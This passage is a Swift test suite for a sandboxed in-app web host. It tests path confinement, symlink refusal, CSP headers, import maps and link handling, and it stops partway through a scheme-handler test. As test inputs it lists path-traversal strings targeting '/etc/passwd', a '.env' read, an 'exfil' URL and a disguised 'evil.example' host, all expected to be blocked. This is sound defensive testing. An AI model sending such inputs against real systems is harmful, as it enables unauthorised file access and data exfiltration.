import CryptoKit
import Foundation
import Network
import Testing
import UIKit
import WebKit

@testable import Oppi

// MARK: - Unit tests (no WebView)

@Suite("Sandbox web host: path confinement, CSP, import map, MIME, navigation")
struct SandboxWebHostSchemeUnitTests {
    @Test("path confinement refuses traversal, encoded traversal, absolute, and /files/current paths", arguments: [
        "",
        "/",
        "/etc/passwd",
        "~/secret.txt",
        "../secret.txt",
        "a/../../secret.txt",
        "sub/..",
        "%2e%2e/secret.txt",
        "%2E%2e/secret.txt",
        "%252e%252e/secret.txt",
        "a/%2e%2e/b",
        "a%2fb",
        "a\\b.js",
        "a%5cb.js",
        "a\0b.js",
        "a%00b.js",
        "file:///etc/passwd",
        "https://example.com/a.js",
        "files/current",
        "files/current/sidecars",
        "files/current/media-info",
        "files/current/media-artwork",
        "a//b.js",
        "dir/",
    ])
    func pathConfinementRefusesUnsafePaths(path: String) {
        #expect(throws: PageSourceError.forbidden) {
            _ = try SandboxWebPathConfinement.normalizeRelativePath(path)
        }
    }

    @Test("path confinement accepts safe relative paths and normalizes dot segments")
    func pathConfinementAcceptsSafeRelativePaths() throws {
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("index.html") == "index.html")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("./style.css") == "style.css")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("assets/img/hero.png") == "assets/img/hero.png")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("assets/./app.mjs") == "assets/app.mjs")
    }

    @Test("scheme route parser enforces host match, prefix, and raw percent-encoded traversal")
    func schemeRouteParserEnforcesHostAndEncoding() throws {
        let host = "view-1234"
        let pageURL = testUnwrap(URL(string: "oppi-view://view-1234/page/sub/app.js"))
        #expect(try SandboxWebPathConfinement.parseSchemeRoute(from: pageURL, expectedHost: host) == .page(relativePath: "sub/app.js"))

        let libURL = testUnwrap(URL(string: "oppi-view://view-1234/lib/three/0.187.0/addons/controls/OrbitControls.js"))
        #expect(
            try SandboxWebPathConfinement.parseSchemeRoute(from: libURL, expectedHost: host)
                == .lib(name: "three", version: "0.187.0", relativePath: "addons/controls/OrbitControls.js")
        )

        let forbiddenURLs = [
            "oppi-view://other-view/page/index.html",
            "https://view-1234/page/index.html",
            "oppi-view://view-1234/secret.txt",
            "oppi-view://view-1234/page/%2e%2e/secret.txt",
            "oppi-view://view-1234/page/%252e%252e/secret.txt",
            "oppi-view://view-1234/lib/three/0.187.0",
            "oppi-view://view-1234/files/current",
        ]
        for raw in forbiddenURLs {
            let url = testUnwrap(URL(string: raw))
            #expect(throws: PageSourceError.forbidden) {
                _ = try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: host)
            }
        }
    }

    @Test("local folder page source refuses every symlink below its root, returns 404 for missing files")
    func localFolderPageSourceConfinement() async throws {
        let fm = FileManager.default
        let base = fm.temporaryDirectory.appendingPathComponent("oppi-page-source-\(UUID().uuidString)", isDirectory: true)
        let pageRoot = base.appendingPathComponent("page", isDirectory: true)
        let outsideDir = base.appendingPathComponent("outside", isDirectory: true)
        try fm.createDirectory(at: pageRoot, withIntermediateDirectories: true)
        try fm.createDirectory(at: outsideDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: base) }

        let styleFile = pageRoot.appendingPathComponent("style.css")
        try Data("body { color: red; }".utf8).write(to: styleFile)
        let outsideSecret = outsideDir.appendingPathComponent("secret.txt")
        try Data("top-secret".utf8).write(to: outsideSecret)

        // Symlink to outside file
        let escapingFileLink = pageRoot.appendingPathComponent("escape.txt")
        try fm.createSymbolicLink(at: escapingFileLink, withDestinationURL: outsideSecret)

        // Symlink to outside directory
        let escapingDirLink = pageRoot.appendingPathComponent("escape-dir")
        try fm.createSymbolicLink(at: escapingDirLink, withDestinationURL: outsideDir)

        // Dangling symlink
        let danglingLink = pageRoot.appendingPathComponent("dangling.txt")
        try fm.createSymbolicLink(atPath: danglingLink.path, withDestinationPath: "/nonexistent/outside/path")

        // Valid internal symlink pointing inside pageRoot
        let internalLink = pageRoot.appendingPathComponent("alias.css")
        try fm.createSymbolicLink(at: internalLink, withDestinationURL: styleFile)

        let source = LocalFolderPageSource(rootURL: pageRoot)

        let (cssData, cssMime) = try await source.read(relativePath: "style.css")
        #expect(String(decoding: cssData, as: UTF8.self) == "body { color: red; }")
        #expect(cssMime == "text/css")

        // Even a symlink that stays inside the root is refused: no link is followed below it.
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "alias.css")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape-dir/secret.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape-dir/missing.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "dangling.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "../outside/secret.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "%2e%2e/outside/secret.txt")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "missing.css")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "style.css/inner.css")
        }

        // The root is pinned when the source is made: swapping its folder for a
        // symlink to elsewhere afterwards never serves the other folder.
        try Data("top-secret".utf8).write(to: outsideDir.appendingPathComponent("style.css"))
        try fm.moveItem(at: pageRoot, to: base.appendingPathComponent("page-moved", isDirectory: true))
        try fm.createSymbolicLink(at: pageRoot, withDestinationURL: outsideDir)
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "style.css")
        }
    }

    @Test("local folder confined directory resolves a real subfolder and refuses a linked one")
    func localFolderConfinedDirectory() throws {
        let fm = FileManager.default
        let base = fm.temporaryDirectory.appendingPathComponent("oppi-confined-dir-\(UUID().uuidString)", isDirectory: true)
        let workspace = base.appendingPathComponent("workspace", isDirectory: true)
        let outside = base.appendingPathComponent("outside", isDirectory: true)
        try fm.createDirectory(at: workspace.appendingPathComponent("demo/sub"), withIntermediateDirectories: true)
        try fm.createDirectory(at: outside, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: base) }
        try fm.createSymbolicLink(at: workspace.appendingPathComponent("linked"), withDestinationURL: outside)

        let resolved = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "demo/sub", within: workspace)
        let expected = URL(fileURLWithPath: try #require(realpath(workspace.path, nil).map { pointer in
            defer { free(pointer) }
            return String(cString: pointer)
        })).appendingPathComponent("demo/sub")
        #expect(resolved.standardizedFileURL.path == expected.standardizedFileURL.path)
        #expect(throws: PageSourceError.forbidden) {
            _ = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "linked", within: workspace)
        }
        #expect(throws: PageSourceError.forbidden) {
            _ = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "../outside", within: workspace)
        }
    }

    @Test("server workspace page source scopes to base directory and propagates 403/404")
    func serverWorkspacePageSourceConfinementAndErrors() async throws {
        let recorded = LockedArray<String>()
        let source = try #require(ServerWorkspacePageSource(baseDirectory: "reports/q4") { path in
            recorded.append(path)
            switch path {
            case "reports/q4/app.mjs":
                return Data("export const ok = 1;".utf8)
            case "reports/q4/.env":
                throw APIError.server(status: 403, message: "Credential file refused")
            default:
                throw APIError.server(status: 404, message: "Not found")
            }
        })

        let (jsData, jsMime) = try await source.read(relativePath: "app.mjs")
        #expect(String(decoding: jsData, as: UTF8.self) == "export const ok = 1;")
        #expect(jsMime == "text/javascript")
        #expect(recorded.snapshot == ["reports/q4/app.mjs"])

        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: ".env")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "missing.json")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "../secrets.txt")
        }
        // Traversal must never reach the server closure.
        #expect(recorded.snapshot.count == 3)

        // A folder that is absolute or leaves its root is not a page folder.
        for base in ["/", "/Users/me/site", "~/site", "../site", "reports/../../etc"] {
            #expect(ServerWorkspacePageSource(baseDirectory: base) { _ in Data() } == nil, "\(base)")
        }
        let root = try #require(ServerWorkspacePageSource(baseDirectory: ".") { _ in Data() })
        #expect(try root.resolveServerPath(for: "index.css") == "index.css")
    }

    @Test("a library file is read only at its manifest path, never a same-named bundle file")
    func libraryFileReadsExactManifestPathOnly() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("oppi-lib-exact-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        // Only a top-level file of the same name exists, not the manifest's path.
        try Data("export const wrong = 1;".utf8).write(to: root.appendingPathComponent("demo.mjs"))
        let manifest = try SandboxWebLibraryManifest.decode(from: Data("""
        {"resources": "r", "libraries": [{"name": "demo", "version": "1.0.0", "runtime": "web",
          "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}], "importMap": {"demo": "demo.mjs"}}]}
        """.utf8))
        #expect(throws: PageSourceError.notFound) {
            _ = try manifest.readLibraryFile(name: "demo", version: "1.0.0", relativePath: "demo.mjs", resourceRootURL: root)
        }

        let libDir = root.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        try Data("export const right = 1;".utf8).write(to: libDir.appendingPathComponent("demo.mjs"))
        let file = try manifest.readLibraryFile(name: "demo", version: "1.0.0", relativePath: "demo.mjs", resourceRootURL: root)
        #expect(String(decoding: file.data, as: UTF8.self) == "export const right = 1;")
        #expect(file.mimeType == "text/javascript")
    }

    @Test("hosted document CSP enforces RD4 unsafe-inline, connect-src self/blob/data, and zero remote network")
    func hostedDocumentCSPMatchesSpecAndPhase0() {
        let policy = SandboxWebHost.hostedDocumentContentSecurityPolicy
        #expect(policy.contains("default-src 'none'"))
        #expect(policy.contains("script-src oppi-view: 'unsafe-inline'"))
        #expect(!policy.contains("nonce-"))
        #expect(policy.contains("style-src oppi-view: 'unsafe-inline'"))
        #expect(policy.contains("img-src oppi-view: data: blob:"))
        #expect(policy.contains("font-src oppi-view:"))
        #expect(policy.contains("media-src oppi-view: blob:"))
        #expect(policy.contains("connect-src 'self' blob: data:;"))
        #expect(policy.contains("worker-src 'none'"))
        #expect(policy.contains("frame-src 'none'"))
        #expect(policy.contains("object-src 'none'"))
        #expect(policy.contains("frame-ancestors 'none'"))
        #expect(policy.contains("base-uri 'none'"))
        #expect(policy.contains("form-action 'none'"))
        #expect(!policy.contains("http:"))
        #expect(!policy.contains("https:"))
    }

    @Test("import map builder reads manifest web libraries and injects after head or at document start")
    func importMapBuilderAndInjection() throws {
        let json = """
        {
          "resources": "clients/apple/Oppi/Resources",
          "libraries": [
            {
              "name": "vega",
              "version": "6.4.0",
              "runtime": "jsc",
              "files": [{"path": "VegaEngine/vega.min.js"}],
              "importMap": {"vega": "vega.min.js"}
            },
            {
              "name": "three",
              "version": "0.187.0",
              "runtime": "web",
              "files": [
                {"path": "Libraries/three/0.187.0/three.module.js"},
                {"path": "Libraries/three/0.187.0/addons/controls/OrbitControls.js"}
              ],
              "importMap": {
                "three": "three.module.js",
                "three/addons/": "addons/"
              }
            },
            {
              "name": "oppi",
              "version": "1.0.0",
              "runtime": "web",
              "files": [{"path": "Libraries/oppi/1.0.0/stage.js"}],
              "importMap": {"oppi/stage": "/lib/oppi/1.0.0/stage.js"}
            }
          ]
        }
        """
        let manifest = try SandboxWebLibraryManifest.decode(from: Data(json.utf8))
        let mapJSON = manifest.importMapJSON(forViewHost: "abc-123")
        // JSC libraries must not leak into the web import map.
        #expect(!mapJSON.contains("vega"))
        #expect(mapJSON.contains(#""three":"oppi-view://abc-123/lib/three/0.187.0/three.module.js""#))
        #expect(mapJSON.contains(#""three/addons/":"oppi-view://abc-123/lib/three/0.187.0/addons/""#))
        #expect(mapJSON.contains(#""oppi/stage":"oppi-view://abc-123/lib/oppi/1.0.0/stage.js""#))

        let withHead = SandboxWebHost.injectImportMap(mapJSON, into: "<!doctype html><html><HEAD><title>T</title></HEAD><body></body></html>")
        #expect(withHead.contains("<HEAD><script type=\"importmap\">\(mapJSON)</script><title>T</title>"))

        let fragment = SandboxWebHost.injectImportMap(mapJSON, into: "<div>No head</div>")
        #expect(fragment.hasPrefix("<script type=\"importmap\">\(mapJSON)</script><div>No head</div>"))

        // Bundled protocol/libraries.json exposes three, three/addons/, and oppi/stage.
        let bundled = SandboxWebLibraryManifest.loadBundled(bundle: Bundle(for: HTMLRenderView.self))
        let bundledMap = bundled.importMapJSON(forViewHost: "abc-123")
        #expect(bundledMap.contains(#""three":"oppi-view://abc-123/lib/three/0.187.0/three.module.js""#))
        #expect(bundledMap.contains(#""three/addons/":"oppi-view://abc-123/lib/three/0.187.0/addons/""#))
        #expect(bundledMap.contains(#""oppi/stage":"oppi-view://abc-123/lib/oppi/1.0.0/stage.js""#))
        #expect(!bundledMap.contains("vega"))
    }

    @Test("bundled web libraries match manifest SHA-256 hashes, stay under 3 MB budget, and resolve every importMap entry")
    func bundledWebLibrariesMatchManifestHashesBudgetAndImportMap() throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let webLibraries = manifest.libraries.filter(\.isWebRuntime)
        #expect(!webLibraries.isEmpty)

        var totalWebBytes = 0
        for library in webLibraries {
            let prefix = "Libraries/\(library.name)/\(library.version)/"
            for file in library.files {
                #expect(file.path.hasPrefix(prefix), "Expected \(file.path) to start with \(prefix)")
                let relativePath = String(file.path.dropFirst(prefix.count))
                let loaded = try manifest.readLibraryFile(
                    name: library.name,
                    version: library.version,
                    relativePath: relativePath,
                    resourceRootURL: appBundle.resourceURL
                )
                let expectedBytes = try #require(file.bytes)
                let expectedSHA256 = try #require(file.sha256)
                #expect(loaded.data.count == expectedBytes, "Size mismatch for \(file.path)")
                let actualSHA256 = SHA256.hash(data: loaded.data)
                    .map { String(format: "%02x", $0) }
                    .joined()
                #expect(actualSHA256 == expectedSHA256, "SHA-256 mismatch for \(file.path)")
                if relativePath.hasSuffix(".js") || relativePath.hasSuffix(".mjs") {
                    #expect(loaded.mimeType == "text/javascript")
                }
                totalWebBytes += loaded.data.count
            }

            for (specifier, rawTarget) in library.importMap {
                let target = rawTarget.hasPrefix("/") ? String(rawTarget.dropFirst()) : rawTarget
                if target.hasSuffix("/") {
                    let matching = library.files.filter { $0.path.hasPrefix(prefix + target) }
                    #expect(!matching.isEmpty, "Import map prefix \(specifier) has no bundled files")
                    for file in matching {
                        let rel = String(file.path.dropFirst(prefix.count))
                        let url = try #require(URL(string: "oppi-view://view-test/lib/\(library.name)/\(library.version)/\(rel)"))
                        #expect(
                            try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: "view-test")
                                == .lib(name: library.name, version: library.version, relativePath: rel)
                        )
                    }
                } else {
                    let url = try #require(URL(string: "oppi-view://view-test/lib/\(library.name)/\(library.version)/\(target)"))
                    #expect(
                        try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: "view-test")
                            == .lib(name: library.name, version: library.version, relativePath: target)
                    )
                    _ = try manifest.readLibraryFile(
                        name: library.name,
                        version: library.version,
                        relativePath: target,
                        resourceRootURL: appBundle.resourceURL
                    )
                }
            }
        }

        let budgetBytes = 3 * 1024 * 1024
        #expect(totalWebBytes > 0)
        #expect(totalWebBytes <= budgetBytes)
    }

    @Test("MIME mapping covers JS modules, CSS, images, fonts, JSON, CSV, and glTF/GLB", arguments: [
        ("app.js", "text/javascript", "text/javascript; charset=utf-8"),
        ("mod.mjs", "text/javascript", "text/javascript; charset=utf-8"),
        ("style.css", "text/css", "text/css; charset=utf-8"),
        ("index.html", "text/html", "text/html; charset=utf-8"),
        ("data.json", "application/json", "application/json; charset=utf-8"),
        ("rows.csv", "text/csv", "text/csv; charset=utf-8"),
        ("hero.png", "image/png", "image/png"),
        ("photo.jpg", "image/jpeg", "image/jpeg"),
        ("icon.svg", "image/svg+xml", "image/svg+xml; charset=utf-8"),
        ("font.woff2", "font/woff2", "font/woff2"),
        ("font.ttf", "font/ttf", "font/ttf"),
        ("scene.gltf", "model/gltf+json", "model/gltf+json"),
        ("scene.glb", "model/gltf-binary", "model/gltf-binary"),
        ("unknown.bin", "application/octet-stream", "application/octet-stream"),
    ])
    func mimeMapping(path: String, expectedMime: String, expectedHeader: String) {
        let mime = SandboxWebMIME.mimeType(forPath: path)
        #expect(mime == expectedMime)
        #expect(SandboxWebMIME.contentTypeHeader(for: mime) == expectedHeader)
    }

    @Test("hosted document navigation allows only its own view host and tapped http(s) links", arguments: [
        ("oppi-view://view-a/page/index.html", WKNavigationType.other, SandboxWebHost.NavigationDecision.allow),
        ("oppi-view://view-a/page/sub.html", .linkActivated, .allow),
        ("oppi-view://view-a/page/submit", .formSubmitted, .cancel),
        ("oppi-view://view-b/page/index.html", .other, .cancel),
        ("oppi-view://view-b/page/index.html", .linkActivated, .cancel),
        ("https://example.com/docs", .linkActivated, .openExternally(URL(string: "https://example.com/docs")!)),
        ("http://example.com/docs", .linkActivated, .openExternally(URL(string: "http://example.com/docs")!)),
        ("https://example.com/auto", .other, .cancel),
        ("https://example.com/post", .formSubmitted, .cancel),
        ("https://example.com/files/current?path=/etc/passwd", .linkActivated, .cancel),
        ("about:blank", .other, .cancel),
        ("file:///etc/passwd", .linkActivated, .cancel),
        ("mailto:test@example.com", .linkActivated, .cancel),
    ])
    func hostedDocumentNavigationDecisions(
        urlString: String,
        type: WKNavigationType,
        expected: SandboxWebHost.NavigationDecision
    ) {
        let url = testUnwrap(URL(string: urlString))
        #expect(
            SandboxWebHost.navigationDecision(
                .document,
                url: url,
                navigationType: type,
                allowedViewHost: "view-a"
            ) == expected
        )
    }

    @Test("hosted newWindowLink blocks programmatic window.open and allows only tapped http(s)")
    func hostedNewWindowLink() {
        let link = testUnwrap(URL(string: "https://example.com/docs"))
        #expect(SandboxWebHost.newWindowLink(for: link, navigationType: .linkActivated) == link)
        #expect(SandboxWebHost.newWindowLink(for: link, navigationType: .other) == nil)
        #expect(SandboxWebHost.newWindowLink(for: URL(string: "oppi-view://view-b/page/a.html"), navigationType: .linkActivated) == nil)
        #expect(SandboxWebHost.newWindowLink(for: URL(string: "https://example.com/files/current"), navigationType: .linkActivated) == nil)
    }

    @Test("the open-link confirm shortens a long address in the middle and keeps scheme and host whole")
    func linkAddressForDisplay() throws {
        let short = try #require(URL(string: "https://example.com/exfil?d=secret-row"))
        #expect(SandboxWebHost.linkAddressForDisplay(short) == short.absoluteString)

        let long = try #require(URL(string: "https://example.com:8443/exfil?d=" + String(repeating: "x", count: 5000) + "END"))
        let shown = SandboxWebHost.linkAddressForDisplay(long)
        #expect(shown.count <= SandboxWebHost.linkAddressLimit)
        #expect(shown.hasPrefix("https://example.com:8443/exfil?d=xxx"))
        #expect(shown.hasSuffix("xxxEND"))
        #expect(shown.contains("…"))

        // A long user info cannot hide the real host.
        let disguised = try #require(URL(string: "https://trusted.example" + String(repeating: "a", count: 2000)
            + "@evil.example/" + String(repeating: "p", count: 2000)))
        let disguisedShown = SandboxWebHost.linkAddressForDisplay(disguised)
        #expect(disguisedShown.count <= SandboxWebHost.linkAddressLimit)
        #expect(disguisedShown.hasPrefix("https://trusted.example"))
        #expect(disguisedShown.contains("@evil.example/"))

        // A host longer than a DNS name is shortened too, keeping its ends.
        let longHost = try #require(URL(string: "https://" + String(repeating: "h", count: 600) + ".evil.example:8443/"
            + String(repeating: "p", count: 600) + "END"))
        let longHostShown = SandboxWebHost.linkAddressForDisplay(longHost)
        #expect(longHostShown.count <= SandboxWebHost.linkAddressLimit)
        #expect(longHostShown.hasPrefix("https://hhh"))
        #expect(longHostShown.contains(".evil.example:8443/ppp"))
        #expect(longHostShown.hasSuffix("pppEND"))
    }

    @MainActor
    @Test("FileViewerFileAccess hosts workspace, revision and session pages, never host or session-touched ones")
    func fileViewerFileAccessWiresPageSources() async throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("oppi-fva-\(UUID().uuidString)", isDirectory: true)
        let sub = root.appendingPathComponent("demo", isDirectory: true)
        try fm.createDirectory(at: sub, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        try Data("/* ok */".utf8).write(to: sub.appendingPathComponent("style.css"))

        let localAccess = FileViewerFileAccess(
            source: .workspaceFile,
            serverId: DeviceHostIdentity.serverId,
            workspaceId: DeviceHostIdentity.defaultWorkspaceId,
            worktreeId: nil,
            sessionId: nil,
            workspaceRuntime: nil
        )
        let localContent = localAccess.fullScreenContent(
            text: "<html><head><link rel='stylesheet' href='./style.css'></head></html>",
            sourcePath: "demo/index.html",
            api: nil,
            audioPlayer: nil,
            localWorkspaceRootURL: root
        )
        guard case .html(_, let localPath, let localCtx?) = localContent else {
            Issue.record("Expected hosted .html content for local workspace")
            return
        }
        #expect(localPath == "demo/index.html")
        #expect(localCtx.entryRelativePath == "index.html")
        let (cssBytes, cssMime) = try await localCtx.pageSource.read(relativePath: "style.css")
        #expect(String(decoding: cssBytes, as: UTF8.self) == "/* ok */")
        #expect(cssMime == "text/css")

        let serverEnv = OppiClientEnvironment(
            baseURL: testUnwrap(URL(string: "https://server.example.com:7749")),
            bearerToken: "test-token"
        )
        let api = APIClient(environment: serverEnv)
        let remoteAccess = FileViewerFileAccess(
            source: .workspaceFile,
            serverId: "sha256:remote",
            workspaceId: "ws-1",
            worktreeId: nil,
            sessionId: nil,
            workspaceRuntime: nil
        )
        let remoteContent = remoteAccess.fullScreenContent(
            text: "<html></html>",
            sourcePath: "reports/index.html",
            api: api,
            audioPlayer: nil,
            localWorkspaceRootURL: nil
        )
        guard case .html(_, let remotePath, let remoteCtx?) = remoteContent else {
            Issue.record("Expected hosted .html content for paired server")
            return
        }
        #expect(remotePath == "reports/index.html")
        #expect(remoteCtx.entryRelativePath == "index.html")

        func pageContext(_ access: FileViewerFileAccess, path: String, localRoot: URL? = nil) -> SandboxWebPageContext? {
            access.makeHTMLPageContext(sourcePath: path, api: api, localWorkspaceRootURL: localRoot)
        }
        func access(_ source: FileBrowserContentSource, revision: String? = nil) -> FileViewerFileAccess {
            var access = FileViewerFileAccess(
                source: source, serverId: "sha256:remote", workspaceId: "ws-1",
                worktreeId: nil, sessionId: "session-1", workspaceRuntime: nil
            )
            access.revision = revision
            return access
        }
        #expect(pageContext(access(.workspaceFile, revision: "HEAD"), path: "reports/index.html") != nil)
        #expect(pageContext(access(.sessionFile(sessionId: "session-1")), path: "out/index.html") != nil)
        // A host file's folder is anywhere on the host: it keeps the single-document view,
        // on a paired server and on This iPhone alike.
        #expect(pageContext(access(.hostFile), path: "/Users/me/site/index.html") == nil)
        #expect(pageContext(access(.hostFile), path: "site/index.html") == nil)
        #expect(pageContext(access(.hostFile), path: "demo/index.html", localRoot: root) == nil)
        let touched = access(.sessionTouched(SessionTouchedFileOrigin(
            sessionId: "session-1", workspaceRuntime: .host, hostMount: "/Users/me/site"
        )))
        #expect(pageContext(touched, path: "/Users/me/site/index.html") == nil)
        #expect(pageContext(touched, path: "index.html") == nil)
        // An absolute path is never a workspace page folder.
        #expect(pageContext(access(.workspaceFile), path: "/etc/index.html") == nil)
        #expect(pageContext(access(.sessionFile(sessionId: "session-1")), path: "/etc/index.html") == nil)
    }
}

private struct MemoryPageSource: PageSource {
    let files: [String: (Data, String)]

    func read(relativePath: String) async throws -> (data: Data, mimeType: String) {
        let normalized = try SandboxWebPathConfinement.normalizeRelativePath(relativePath)
        guard let entry = files[normalized] else {
            throw PageSourceError.notFound
        }
        return entry
    }
}

// MARK: - Scheme handler (real handler, recorded tasks)

@MainActor
@Suite("Sandbox web host: scheme handler responses and task lifetime")
struct SandboxWebSchemeHandlerTests {
    /// What the handler answered one request, as WebKit would see it.
    private final class RecordingSchemeTask: NSObject, WKURLSchemeTask {
        let request: URLRequest
        var responses: [HTTPURLResponse] = []
        var body = Data()
        var finishCount = 0
        var failure: (any Error)?

        init(_ url: String) {
            request = URLRequest(url: testUnwrap(URL(string: url)))
        }

        func didReceive(_ response: URLResponse) {
            responses.append(testUnwrap(response as? HTTPURLResponse))
        }

        func didReceive(_ data: Data) {
            body.append(data)
        }

        func didFinish() {
            finishCount += 1
        }

        func didFailWithError(_ error: any Error) {
            failure = error
        }
    }

    /// Holds every read until `release()`, answering the Nth read with `call-N`.
    private final class GatedPageSource: PageSource, @unchecked Sendable {
        private let lock = NSLock()
        private var callCount = 0
        private var waiting: [CheckedContinuation<Void, Never>] = []

        var calls: Int { lock.withLock { callCount } }

        func read(relativePath: String) async throws -> (data: Data, mimeType: String) {
            var call = 0
            await withCheckedContinuation { (continuation: CheckedContinuation<Void, Never>) in
                lock.withLock {
                    callCount += 1
                    call = callCount
                    waiting.append(continuation)
                }
            }
            return (Data("call-\(call)".utf8), "text/plain")
        }

        func release() {
            let released = lock.withLock {
                defer { waiting.removeAll() }
                return waiting
            }
            released.forEach { $0.resume() }
        }
    }

    private let host = "view-headers"

    @Test("every response, of any type or status, carries the hosted CSP and no-store")
    func everyResponseCarriesHostedCSP() async throws {
        let fm = FileManager.default
        let libRoot = fm.temporaryDirectory.appendingPathComponent("oppi-lib-headers-\(UUID().uuidString)", isDirectory: true)
        let libDir = libRoot.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: libRoot) }
        try Data("export {};".utf8).write(to: libDir.appendingPathComponent("demo.mjs"))
        let manifest = try SandboxWebLibraryManifest.decode(from: Data("""
        {"resources": "r", "libraries": [{"name": "demo", "version": "1.0.0", "runtime": "web",
          "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}], "importMap": {"demo": "demo.mjs"}}]}
        """.utf8))
        let handler = SandboxWebSchemeHandler(
            viewHost: host,
            pageSource: MemoryPageSource(files: [
                "index.html": (Data("<html><head></head></html>".utf8), "text/html"),
                "x.svg": (Data("<svg xmlns='http://www.w3.org/2000/svg'><script>fetch('https://example.com')</script></svg>".utf8), "image/svg+xml"),
                "x.xml": (Data("<r/>".utf8), "application/xml"),
                "x.xhtml": (Data("<html xmlns='http://www.w3.org/1999/xhtml'/>".utf8), "application/octet-stream"),
                "data.json": (Data("{}".utf8), "application/json"),
                "app.js": (Data("1".utf8), "text/javascript"),
            ]),
            manifest: manifest,
            libraryResourceRootURL: libRoot
        )
        let webView = WKWebView(frame: .zero)
        let cases: [(String, Int, String)] = [
            ("page/index.html", 200, "text/html; charset=utf-8"),
            ("page/x.svg", 200, "image/svg+xml; charset=utf-8"),
            ("page/x.xml", 200, "application/xml; charset=utf-8"),
            ("page/x.xhtml", 200, "application/octet-stream"),
            ("page/data.json", 200, "application/json; charset=utf-8"),
            ("page/app.js", 200, "text/javascript; charset=utf-8"),
            ("page/missing.svg", 404, "text/plain; charset=utf-8"),
            ("page/%2e%2e/secret.svg", 403, "text/plain; charset=utf-8"),
            ("elsewhere/x.svg", 403, "text/plain; charset=utf-8"),
            ("lib/demo/1.0.0/demo.mjs", 200, "text/javascript; charset=utf-8"),
            ("lib/demo/1.0.0/missing.mjs", 404, "text/plain; charset=utf-8"),
        ]
        for (path, status, contentType) in cases {
            let task = RecordingSchemeTask("oppi-view://\(host)/\(path)")
            handler.webView(webView, start: task)
            #expect(await waitForMainActorCondition(timeout: .seconds(5)) { task.finishCount == 1 }, "\(path)")
            let response = try #require(task.responses.first, "\(path)")
            #expect(response.statusCode == status, "\(path)")
            #expect(response.value(forHTTPHeaderField: "Content-Type") == contentType, "\(path)")
            #expect(
                response.value(forHTTPHeaderField: "Content-Security-Policy") == SandboxWebHost.hostedDocumentContentSecurityPolicy,
                "\(path)"
            )
            #expect(response.value(forHTTPHeaderField: "Cache-Control") == "no-store", "\(path)")
        }
    }

    @Test("HTML gets the import map only when the manifest has web imports")
    func importMapInjectedOnlyWhenNonEmpty() async throws {
        let html = "<html><head><title>T</title></head></html>"
        let source = MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")])
        let webView = WKWebView(frame: .zero)

        let plain = SandboxWebSchemeHandler(viewHost: host, pageSource: source, manifest: .empty)
        let plainTask = RecordingSchemeTask("oppi-view://\(host)/page/index.html")
        plain.webView(webView, start: plainTask)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { plainTask.finishCount == 1 })
        #expect(String(decoding: plainTask.body, as: UTF8.self) == html)

        let manifest = try SandboxWebLibraryManifest.decode(from: Data("""
        {"resources": "r", "libraries": [{"name": "demo", "version": "1.0.0", "runtime": "web",
          "files": [{"path": "demo.mjs"}], "importMap": {"demo": "demo.mjs"}}]}
        """.utf8))
        let mapped = SandboxWebSchemeHandler(viewHost: host, pageSource: source, manifest: manifest)
        let mappedTask = RecordingSchemeTask("oppi-view://\(host)/page/index.html")
        mapped.webView(webView, start: mappedTask)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { mappedTask.finishCount == 1 })
        #expect(String(decoding: mappedTask.body, as: UTF8.self).contains("<head><script type=\"importmap\">"))
    }

    @Test("a stopped request is never answered, and a later request on the same task identity is")
    func stoppedThenRestartedTaskGetsOneAnswer() async throws {
        let source = GatedPageSource()
        let handler = SandboxWebSchemeHandler(viewHost: host, pageSource: source, manifest: .empty)
        let webView = WKWebView(frame: .zero)
        // One object, so the second start reuses the first's ObjectIdentifier exactly.
        let task = RecordingSchemeTask("oppi-view://\(host)/page/data.txt")

        handler.webView(webView, start: task)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 1 })
